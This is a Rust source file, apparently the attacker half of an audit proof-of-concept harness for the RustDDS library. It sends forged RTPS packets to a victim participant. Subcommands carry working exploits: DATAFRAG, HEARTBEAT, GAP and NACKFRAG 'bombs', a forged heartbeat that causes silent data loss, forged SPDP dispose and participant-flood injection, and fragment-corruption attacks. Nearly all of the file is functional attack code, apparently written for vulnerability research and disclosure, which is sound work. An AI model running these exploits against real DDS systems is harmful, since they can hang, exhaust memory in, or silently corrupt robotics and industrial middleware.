//! Attacker process: real RustDDS participant (for discovery/matching) plus
//! forged RTPS submessage injection. See ../PLAN.md Phase 1/2.
//!
//! Subcommands:
//!   baseline <n>          write n benign samples to VulnData (infra self-test)
//!   v1 <n_frags> <data_size_u32> [frag_size]   blind DATAFRAG bomb (no discovery needed)
//!   v3 <count>            HEARTBEAT interval loop bomb (after match)
//!   v2 [base]             GAP interval bomb (after match)
//!   v4 <frag_base>        NACKFRAG BitVec bomb (after match)
//!   v5                    silent data loss: write 10, malicious HB, write 10
//!   v6                    Liveliness Ord local proof (no network)

use rustdds::with_key::{DataReader, DataWriter};
use rustdds::RTPSEntity;
use rustdds::{
  policy::{Durability, Reliability},
  Duration, DomainParticipant, Keyed, QosPolicyBuilder, TopicKind,
};
use serde::{Deserialize, Serialize};
use std::net::SocketAddr;
use std::time::Duration as StdDuration;

use rustdds_audit_poc_harness::*;

const DOMAIN: u16 = 87;

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct Msg {
  pub id: u32,
  pub text: String,
}

impl Keyed for Msg {
  type K = u32;
  fn key(&self) -> u32 {
    self.id
  }
}

fn victim_dst() -> SocketAddr {
  SocketAddr::from(([127, 0, 0, 1], user_unicast_port(0)))
}

fn real_participant() -> (DomainParticipant, DataWriter<Msg>, DataReader<Msg>) {
  let dp = DomainParticipant::new(DOMAIN).expect("attacker participant");
  let qos = QosPolicyBuilder::new()
    .reliability(Reliability::Reliable {
      max_blocking_time: Duration::from_secs(1),
    })
    .durability(Durability::Volatile)
    .build();
  let t_vuln = dp
    .create_topic("VulnData".to_string(), "Msg".to_string(), &qos, TopicKind::WithKey)
    .expect("topic");
  let t_echo = dp
    .create_topic("VulnEcho".to_string(), "Msg".to_string(), &qos, TopicKind::WithKey)
    .expect("topic");
  let t_probe = dp
    .create_topic("Probe".to_string(), "Msg".to_string(), &qos, TopicKind::WithKey)
    .expect("topic");
  let publisher = dp.create_publisher(&qos).expect("publisher");
  let subscriber = dp.create_subscriber(&qos).expect("subscriber");
  let writer = publisher.create_datawriter_cdr::<Msg>(&t_vuln, None).expect("writer");
  let reader = subscriber.create_datareader_cdr::<Msg>(&t_echo, None).expect("reader");
  let probe_writer = publisher.create_datawriter_cdr::<Msg>(&t_probe, None).expect("probe writer");
  // Keepalive probe: proves victim event loop is alive (probe counter keeps
  // growing in victim output) or hung (counter stalls while tick thread runs).
  std::thread::spawn(move || {
    let mut n: u32 = 0;
    loop {
      std::thread::sleep(StdDuration::from_millis(500));
      n += 1;
      let _ = probe_writer.write(Msg { id: 999_999, text: format!("probe-{}", n) }, None);
    }
  });
  eprintln!("ATTACKER_WRITER_GUID={:?}", writer.guid());
  eprintln!("ATTACKER_READER_GUID={:?}", reader.guid());
  eprintln!("ATTACKER_PARTICIPANT_GUID={:?}", dp.guid());
  (dp, writer, reader)
}

fn wait_match(_writer: &DataWriter<Msg>, secs: u64) {
  // rustdds status-query APIs are unimplemented stubs (todo!()), so we just
  // wait a fixed time for SPDP+SEDP to settle (~1-2s each on loopback).
  std::thread::sleep(StdDuration::from_secs(secs));
  eprintln!("WAITED {}s for discovery/match", secs);
}

fn main() {
  env_logger::init();
  let cmd = std::env::args().nth(1).unwrap_or_else(|| "help".into());

  match cmd.as_str() {
    "baseline" => {
      let n: u32 = std::env::args().nth(2).and_then(|a| a.parse().ok()).unwrap_or(10);
      let (_dp, writer, _r) = real_participant();
      wait_match(&writer, 6);
      for i in 0..n {
        writer
          .write(Msg { id: i, text: format!("benign #{}", i) }, None)
          .expect("write");
        std::thread::sleep(StdDuration::from_millis(150));
      }
      eprintln!("BASELINE_WROTE {}", n);
      std::thread::sleep(StdDuration::from_secs(2));
    }

    "v1" => {
      // Blind DATAFRAG bomb — reader_id = builtin SEDP publications reader.
      let n: usize = std::env::args().nth(2).and_then(|a| a.parse().ok()).unwrap_or(1);
      let dsize: u32 = std::env::args().nth(3).and_then(|a| a.parse().ok()).unwrap_or(0xFFFF_FFFF);
      let fsize: u16 = std::env::args().nth(4).and_then(|a| a.parse().ok()).unwrap_or(8);
      let dst = victim_dst();
      eprintln!("V1 sending {} DATAFRAG(s) dsize={} fsize={} -> {}", n, dsize, fsize, dst);
      for i in 0..n {
        let prefix = make_prefix(1000 + i as u64);
        // CDR-encapsulated payload: [0x00,0x03(encapsulation BE),0x00,0x00(options)] + data
        let payload = [0x00u8, 0x03, 0x00, 0x00, 0xAA, 0xBB, 0xCC, 0xDD];
        let pkt = assemble(
          prefix,
          &[datafrag(
            SEDP_PUBS_READER,
            SEDP_PUBS_WRITER,
            (i as i64) + 1,
            1,    // fragment_starting_num
            1,    // fragments_in_submessage
            fsize,
            dsize,
            &payload,
          )],
        );
        let sent = send_packet(&pkt, dst).expect("send");
        eprintln!("V1 packet {} sent {} bytes", i, sent);
      }
    }

    "v3" => {
      let count_base: i32 = std::env::args().nth(2).and_then(|a| a.parse().ok()).unwrap_or(1_000_000_000);
      // optional 3rd arg: last_sn (default i64::MAX-1; i64::MAX triggers debug overflow panic)
      let last_sn: i64 = std::env::args().nth(3).and_then(|a| a.parse().ok()).unwrap_or(i64::MAX - 1);
      let (dp, _w, _r) = real_participant();
      wait_match(&_w, 6);
      std::thread::sleep(StdDuration::from_secs(2));
      let prefix: [u8; 12] = guid_prefix_bytes(&dp.guid());
      eprintln!("V3 forging HEARTBEAT first=2 last=i64MAX-1 from real prefix, to builtin SEDP reader");
      let pkt = assemble(
        prefix,
        &[heartbeat(
          SEDP_PUBS_READER,
          SEDP_PUBS_WRITER,
          2,
          last_sn,
          count_base,
        )],
      );
      let sent = send_packet(&pkt, victim_dst()).expect("send");
      eprintln!("V3 sent {} bytes", sent);
    }

    "v2" => {
      let base: i64 = std::env::args()
        .nth(2)
        .and_then(|a| a.parse().ok())
        .unwrap_or(0x0000_0100_0000_0000); // 2^40 by default
      let (dp, _w, _r) = real_participant();
      wait_match(&_w, 6);
      std::thread::sleep(StdDuration::from_secs(2));
      let prefix: [u8; 12] = guid_prefix_bytes(&dp.guid());
      // gap_start must exceed the proxy ack_base (raised by real SPDP/SEDP
      // traffic during discovery) to enter the unbounded else-branch loop.
      let gap_start: i64 = std::env::args().nth(3).and_then(|a| a.parse().ok()).unwrap_or(10000);
      eprintln!("V2 forging GAP gap_start={} base={} num_bits=0", gap_start, base);
      let pkt = assemble(
        prefix,
        &[gap(SEDP_PUBS_READER, SEDP_PUBS_WRITER, gap_start, base, 0, &[])],
      );
      let sent = send_packet(&pkt, victim_dst()).expect("send");
      eprintln!("V2 sent {} bytes", sent);
      std::thread::sleep(StdDuration::from_secs(15)); // keep probe flow alive
    }

    "v4" => {
      let frag_base: u32 = std::env::args().nth(2).and_then(|a| a.parse().ok()).unwrap_or(0xFFFF_FFFF);
      let (_dp, _w, r) = real_participant();
      wait_match(&_w, 6);
      std::thread::sleep(StdDuration::from_secs(2));
      let prefix: [u8; 12] = guid_prefix_bytes(&r.guid());
      let reader_entity: [u8; 4] = entity_wire_bytes(&r.guid());
      // victim user writer entity from env (hex, printed by victim)
      let writer_entity: [u8; 4] = match std::env::var("VICTIM_WRITER_ENTITY_HEX") {
        Ok(s) => {
          let b = hex_to_bytes(&s);
          [b[0], b[1], b[2], b[3]]
        }
        Err(_) => SEDP_PUBS_WRITER,
      };
      eprintln!(
        "V4 forging NACKFRAG writer_entity={:02x?} reader_entity={:02x?} writer_sn=1 frag_base={} num_bits=1",
        writer_entity, reader_entity, frag_base
      );
      let pkt = assemble(
        prefix,
        &[nackfrag(
          reader_entity, // our real reader — victim's writer has its proxy via SEDP
          writer_entity, // victim's writer (the target)
          1,
          frag_base,
          1,
          &[0x8000_0000], // RTPS bitmap bit0 = MSB of first word
        )],
      );
      let sent = send_packet(&pkt, victim_dst()).expect("send");
      eprintln!("V4 sent {} bytes", sent);
      std::thread::sleep(StdDuration::from_secs(12)); // keep probe flow alive
    }

    "v5" => {
      // Silent data loss: benign samples -> malicious HEARTBEAT(first=i64::MAX)
      // -> benign samples again; victim receives only the first batch.
      let (_dp, writer, _r) = real_participant();
      wait_match(&writer, 6);
      // Get the victim reader's entity id from env (victim prints it).
      let victim_reader_guid = std::env::var("VICTIM_READER_GUID").unwrap_or_default();
      eprintln!("V5 victim reader guid env = {}", victim_reader_guid);
      // Parse "GUID { prefix: [..], entity_id: .. }" debug is messy; instead we
      // target the builtin SEDP reader for the state-corruption step, but data
      // loss needs the user reader. We use the USER path: writer entity of the
      // real writer, reader entity parsed from the guid printed by victim.
      // Fallback: builtin path.
      for i in 0..10u32 {
        writer.write(Msg { id: 1000 + i, text: "phase-A".into() }, None).expect("write");
        std::thread::sleep(StdDuration::from_millis(150));
      }
      eprintln!("V5 phase-A written (10)");
      std::thread::sleep(StdDuration::from_secs(3));
      // Malicious heartbeat on the REAL user writer guid: pushes ack_base to MAX
      // for the user reader proxy.
      let writer_guid = writer.guid();
      let prefix: [u8; 12] = guid_prefix_bytes(&writer_guid);
      let writer_entity: [u8; 4] = entity_wire_bytes(&writer_guid);
      // victim user reader entity id: pass via env VICTIM_READER_ENTITY (4-byte hex like 000000c7 style "xx:xx:xx:xx")
      let reader_entity = parse_entity_env("VICTIM_READER_ENTITY");
      eprintln!(
        "V5 forged HB first=i64::MAX last=i64::MAX reader_entity={:02x?} writer_entity={:02x?}",
        reader_entity, writer_entity
      );
      let pkt = assemble(
        prefix,
        &[heartbeat(reader_entity, writer_entity, i64::MAX, i64::MAX, 2_000_000_001)],
      );
      send_packet(&pkt, victim_dst()).expect("send v5 hb");
      eprintln!("V5 malicious HB sent");
      std::thread::sleep(StdDuration::from_secs(3));
      for i in 0..10u32 {
        writer.write(Msg { id: 2000 + i, text: "phase-B".into() }, None).expect("write");
        std::thread::sleep(StdDuration::from_millis(150));
      }
      eprintln!("V5 phase-B written (10) — if bug present, victim shows only phase-A");
      std::thread::sleep(StdDuration::from_secs(8));
    }

    "v9" => {
      // SPDP forged dispose: evict a discovered participant (by default the
      // real attacker participant itself, from a FAKE source prefix).
      // Control: dispose an UNKNOWN guid -> no effect.
      let target_known: bool = std::env::args().nth(2).map(|s| s != "ctrl").unwrap_or(true);
      let (dp, w, _r) = real_participant();
      wait_match(&w, 6);
      std::thread::sleep(StdDuration::from_secs(2));
      let fake_prefix = make_prefix(0xBEEF);
      let target_guid: Vec<u8> = if target_known {
        let mut g = guid_prefix_bytes(&dp.guid()).to_vec();
        g.extend_from_slice(&[0x00, 0x00, 0x01, 0xc1]); // EntityId::PARTICIPANT
        g
      } else {
        let mut g = make_prefix(0x9999).to_vec();
        g.extend_from_slice(&[0x00, 0x00, 0x01, 0xc1]);
        g
      };
      eprintln!(
        "V9 forged SPDP dispose (key-only DATA) from fake prefix, target known={}",
        target_known
      );
      let payload = pl_cdr_params(&[(0x0050, target_guid)]); // PID_PARTICIPANT_GUID
      let pkt = assemble(
        fake_prefix,
        &[data_sub(SPDP_PART_READER, SPDP_PART_WRITER, 1, true, &payload)],
      );
      send_packet(&pkt, victim_dst()).expect("send");
      eprintln!("V9 sent {} bytes", pkt.len());
      std::thread::sleep(StdDuration::from_secs(15)); // observe probe flow
    }

    "v10" => {
      // SPDP participant injection flood: each packet forges a NEW participant
      // (unique prefix + PID_PARTICIPANT_GUID). SPDP reader is best-effort and
      // accepts builtin writers without proxy -> DiscoveryDB grows unbounded.
      let n: u32 = std::env::args().nth(2).and_then(|a| a.parse().ok()).unwrap_or(5000);
      let rate_ms: u64 = std::env::args().nth(3).and_then(|a| a.parse().ok()).unwrap_or(0);
      let (dp, w, _r) = real_participant();
      wait_match(&w, 6);
      std::thread::sleep(StdDuration::from_secs(2));
      eprintln!("V10 injecting {} fake SPDP participants", n);
      let sock = std::net::UdpSocket::bind("127.0.0.1:0").expect("bind");
      for i in 0..n {
        let fake_prefix = make_prefix(0x7000_0000 + i as u64);
        let mut guid = fake_prefix.to_vec();
        guid.extend_from_slice(&[0x00, 0x00, 0x01, 0xc1]); // EntityId::PARTICIPANT
        // alive participant data: required params (protocol version, vendor id,
        // GUID, builtin endpoint set) + long lease so cleanup cannot reclaim
        let mut lease = Vec::new();
        lease.extend_from_slice(&i32::MAX.to_le_bytes()); // sec (infinite-ish)
        lease.extend_from_slice(&0x7fffffffu32.to_le_bytes()); // nanosec
        let payload = pl_cdr_params(&[
            (0x0015, vec![2, 5, 0, 0]), // PID_PROTOCOL_VERSION 2.5
            (0x0016, vec![0x01, 0x13, 0, 0]), // PID_VENDOR_ID
            (0x0050, guid),
            (0x0058, vec![0, 0, 0, 0]), // PID_BUILTIN_ENDPOINT_SET = 0
            (0x0002, lease),
        ]);
        let pkt = assemble(
          fake_prefix,
          &[data_sub(SPDP_PART_READER, SPDP_PART_WRITER, 1, false, &payload)],
        );
        sock.send_to(&pkt, victim_dst()).expect("send");
        if rate_ms > 0 && i % 50 == 0 && i > 0 {
          std::thread::sleep(StdDuration::from_millis(rate_ms));
        }
      }
      eprintln!("V10 sent {} participant injections", n);
      std::thread::sleep(StdDuration::from_secs(5));
    }

    "v8" => {
      // Fragment-integrity attacks on the victim's user reader (VulnData).
      // mode: a = short-payload zero-fill ; b = fragment_size mismatch misoffset
      //      ctrl = normal full fragment stream (control)
      let mode: String = std::env::args().nth(2).unwrap_or("a".into());
      let (_dp, w, _r) = real_participant();
      wait_match(&w, 6);
      std::thread::sleep(StdDuration::from_secs(2));
      let reader_entity = parse_entity_env("VICTIM_READER_ENTITY");
      let writer_guid = w.guid();
      let prefix: [u8; 12] = guid_prefix_bytes(&writer_guid);
      let writer_entity: [u8; 4] = entity_wire_bytes(&writer_guid);
      let body = cdr_msg(0x4141_4141, "BBBBBBBBBBBBBBBB"); // id="AAAA", text 16x'B'
      let payload = cdr_payload(&body); // 4B encaps + 28B body = 32B total
      let data_size = payload.len() as u32; // 32: fragment offsets cover the WHOLE payload
      assert_eq!(data_size, 32, "sample layout drift");
      let fs8: u16 = 8;
      let sn: i64 = std::env::var("V8_SN").ok().and_then(|s| s.parse().ok()).unwrap_or(1);
      eprintln!(
        "V8 mode={} reader={:02x?} writer={:02x?} data_size={} sn={}",
        mode, reader_entity, writer_entity, data_size, sn
      );
      let df = |start: u32, count: u16, fs: u16, chunk: &[u8]| {
        datafrag(reader_entity, writer_entity, sn, start, count, fs, data_size, chunk)
      };
      // payload slices are relative to SerializedPayload VALUE (after 4B encaps),
      // so fragment byte offsets map to body bytes: frag k covers body[8k..8k+8].
      let subs: Vec<Vec<u8>> = match mode.as_str() {
        // payload layout: [0..4]=encaps [4..8]=id [8..12]=strlen [12..28]=text+NUL+pad
        // normal: 4 frags of 8B
        "ctrl" => vec![
          df(1, 1, fs8, &payload[0..8]),
          df(2, 1, fs8, &payload[8..16]),
          df(3, 1, fs8, &payload[16..24]),
          df(4, 1, fs8, &payload[24..32]),
        ],
        // short-payload: frag2 (non-last) carries only 4B (id+len); text[0..4]
        // (payload 12..16) stays ZERO -> delivered text has 4 leading NULs
        "a" => vec![
          df(1, 1, fs8, &payload[0..8]),
          df(2, 1, fs8, &payload[8..12]), // SHORT: 4 of 8 bytes
          df(3, 1, fs8, &payload[16..24]),
          df(4, 1, fs8, &payload[24..32]),
        ],
        // misoffset: frag3 declared with fragment_size=4 -> assembler (fixed at 8)
        // writes its 4B at (3-1)*8=16..20 = text[4..8] overwritten with "EFGH";
        // payload 20..24 (text[8..12]) stays zero since normal frag3 is skipped
        "b" => vec![
          df(1, 1, fs8, &payload[0..8]),
          df(2, 1, fs8, &payload[8..16]),
          df(3, 1, 4, b"EFGH"), // fs=4, payload 4B, lands at 16..20
          df(4, 1, fs8, &payload[24..32]),
        ],
        _ => panic!("unknown mode"),
      };
      let pkt = assemble(prefix, &subs);
      let sent = send_packet(&pkt, victim_dst()).expect("send");
      eprintln!("V8 sent {} bytes (mode {})", sent, mode);
      std::thread::sleep(StdDuration::from_secs(6));
    }

    "v4ctrl" => {
      // Diagnostic: ACKNACK with SN-zero request -> writer.rs warn "Request for SN zero!"
      // proves our forged acknack-class packets reach the writer handler.
      let (_dp, _w, r) = real_participant();
      wait_match(&_w, 6);
      std::thread::sleep(StdDuration::from_secs(3));
      let prefix: [u8; 12] = guid_prefix_bytes(&r.guid());
      let reader_entity: [u8; 4] = entity_wire_bytes(&r.guid());
      let writer_entity: [u8; 4] = match std::env::var("VICTIM_WRITER_ENTITY_HEX") {
        Ok(s) => {
          let b = hex_to_bytes(&s);
          [b[0], b[1], b[2], b[3]]
        }
        Err(_) => SEDP_PUBS_WRITER,
      };
      for round in 0..10 {
        let pkt = assemble(
          prefix,
          &[acknack(reader_entity, writer_entity, 0, 1, &[0x8000_0000])],
        );
        send_packet(&pkt, victim_dst()).expect("send acknack");
        eprintln!("V4CTRL acknack round {} sent", round);
        std::thread::sleep(StdDuration::from_secs(2));
      }
    }

    "v6" => {
      // Liveliness Ord self-comparison bug: offered=AUTOMATIC(short) vs
      // requested=MANUAL_BY_TOPIC(long). Per DDS spec these are INCOMPATIBLE.
      use rustdds::policy::Liveliness;
      use std::cmp::Ordering;
      let offered = Liveliness::Automatic { lease_duration: Duration::from_secs(1) };
      let requested = Liveliness::ManualByTopic { lease_duration: Duration::from_secs(100) };
      eprintln!("V6 offered   = {:?}", offered);
      eprintln!("V6 requested = {:?}", requested);
      eprintln!("V6 offered.cmp(requested) = {:?}", offered.cmp(&requested));
      // rustdds QoS check: qos.rs compliance_failure_wrt uses `off < req`
      let violation = matches!(offered.cmp(&requested), Ordering::Greater | Ordering::Equal);
      // Spec-correct semantics: kind AUTOMATIC(0) < MANUAL_BY_TOPIC(2) => offered is
      // WEAKER => must NOT be compatible. If rustdds says offered >= requested, the
      // kind check was bypassed.
      if violation {
        println!("V6_BUG_CONFIRMED: AUTOMATIC(1s) offered >= MANUAL_BY_TOPIC(100s) requested -> QoS kind check bypassed");
        std::process::exit(0);
      } else {
        println!("V6_NOT_REPRODUCED: ordering behaves as spec (offered < requested)");
        std::process::exit(1);
      }
    }

    other => {
      eprintln!("unknown subcommand: {}", other);
      std::process::exit(2);
    }
  }
}

fn parse_entity_env(_name: &str) -> [u8; 4] {
  // SEDP builtin path is used when user entity unavailable; for V5 the user
  // reader entity is printed by victim as bytes and passed hex "aabbccdd".
  match std::env::var("VICTIM_READER_ENTITY") {
    Ok(s) => {
      let b = hex_to_bytes(&s);
      [b[0], b[1], b[2], b[3]]
    }
    Err(_) => SEDP_PUBS_READER,
  }
}

fn hex_to_bytes(s: &str) -> Vec<u8> {
  (0..s.len() / 2)
    .map(|i| u8::from_str_radix(&s[2 * i..2 * i + 2], 16).unwrap_or(0))
    .collect()
}
